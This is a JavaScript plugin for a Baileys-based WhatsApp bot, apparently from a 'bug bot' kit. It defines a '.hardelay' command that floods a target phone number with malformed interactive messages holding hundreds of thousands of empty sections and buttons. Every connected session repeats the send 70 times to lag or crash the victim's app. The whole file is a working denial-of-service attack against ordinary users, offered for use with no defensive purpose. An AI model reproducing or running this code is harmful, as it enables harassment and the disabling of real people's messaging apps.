// plugins/hardelay.js
const { cmd } = require('../rizoo');
const { delay } = require('@whiskeysockets/baileys');
const chalk = require('chalk');

function getConnected() {
    if (typeof global !== 'undefined' && global.activeSockets instanceof Map) {
        const out = [];
        for (const [num, sock] of global.activeSockets.entries()) {
            if (sock && sock.user && typeof sock.relayMessage === 'function') out.push({ number: num, sock });
        }
        return out;
    }
    return [];
}

// ===========================================================
// ORIGINAL KebabDay — hard delay payload
// ===========================================================
async function KebabDay(sock, target) {
    // group status interactive with huge sections + buttons
    await sock.relayMessage(target, {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: {
                        text: 'Ran is here',
                        display_text: 'x9234'
                    },
                    nativeFlowMessage: {
                        buttons: Array.from({ length: 5000 }, () => ({}))
                    }
                }
            }
        }
    }, { participant: { jid: target } });

    // single_select with 505k sections + 500k buttons
    await sock.relayMessage(target, {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: {
                        text: 'cc?⚡️ꦾ',
                        display_text: '\u200C'
                    },
                    nativeFlowMessage: {
                        name: 'single_select',
                        paramsJson: JSON.stringify({
                            icon: 'document',
                            title: 'gayalu!',
                            sections: Array.from({ length: 505555 }, () => ({}))
                        }),
                        buttons: Array.from({ length: 500000 }, () => ({})),
                        enumStatusSourceType: {
                            IMAGE: 0, VIDEO: 1, GIF: 2, AUDIO: 3, TEXT: 4, MUSIC_STANDALONE: 5
                        },
                        utmInfo: { utmSource: '', utmCampaign: '' }
                    }
                }
            }
        }
    }, { participant: { jid: target } });
}

// ===========================================================
// COMMAND: .hardelay <number>
// ===========================================================
cmd({
    pattern: 'hardelay',
    alias: ['hdly', 'hardly'],
    desc: 'Hard delay permanent — 70 loops × 1.3s, 505k sections payload',
    category: 'crash',
    react: '⏳',
    use: '.hardelay 923XXXXXXXXX',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, args, reply, isOwner } = ctx;
    if (!isOwner) return reply('⛔ Yeh command sirf owner ke liye hai.');

    const phone = (args[0] || '').replace(/[^0-9]/g, '');
    if (!phone || phone.length < 10 || phone.length > 15) {
        return reply(`🪧 Format: .hardelay 923XXXXXXXXX`);
    }

    const target = phone + '@s.whatsapp.net';
    const sessions = getConnected();
    if (sessions.length === 0) return reply('❌ ☇ Koi bhi session connected nahi hai.');

    try {
        await conn.sendMessage(from, {
            image: { url: 'https://files.catbox.moe/i64ncr.mp4' },
            caption: `<pre><code class="language-js">𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 𝗥𝗜𝗭𝗢 𝗫 𝗭𝗔𝗜𝗡𝗨 𝗕𝗨𝗚 𝗕𝗢𝗧
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${phone}
┊々 Type: Delay hard permanent
┊々 Status: Success</code></pre>

<b>NOTE: KISI MASOOM BANDE KO BUG NA KARNA (ASAL BUG)</b>

<b>1. QS. Al-Baqarah (2): 185</b>
<blockquote>يُرِيدُ ٱللَّهُ بِكُمُ ٱلْيُسْرَ وَلَا يُرِيدُ بِكُمُ ٱلْعُسْرَ</blockquote>
<blockquote>Latin: Yurīdullāhu bikumul-yusra wa lā yurīdu bikumul-'usr</blockquote>
<blockquote>Meaning: Allah chahta hai tumhare liye aasani, aur nahi chahta tumhare liye mushkil.</blockquote>`,
            parse_mode: 'HTML',
            reply_markup: {
                inline_keyboard: [[
                    { text: 'Check ⵢ Target', url: `https://wa.me/${phone}`, style: 'primary' }
                ]]
            }
        }, { quoted: mek });
    } catch (_) {}

    let ok = 0, fail = 0;
    (async () => {
        for (let i = 0; i < 70; i++) {
            await Promise.allSettled(sessions.map(async ({ sock }) => {
                try {
                    await KebabDay(sock, target);
                    ok++;
                } catch (_) { fail++; }
            }));
            await delay(1300);
        }
        console.log(chalk.green(`✅ hardelay done — OK: ${ok}, FAIL: ${fail}`));
    })();

    console.log(chalk.green(`🚀 hardelay → ${target} × ${sessions.length} sessions × 70 loops`));
});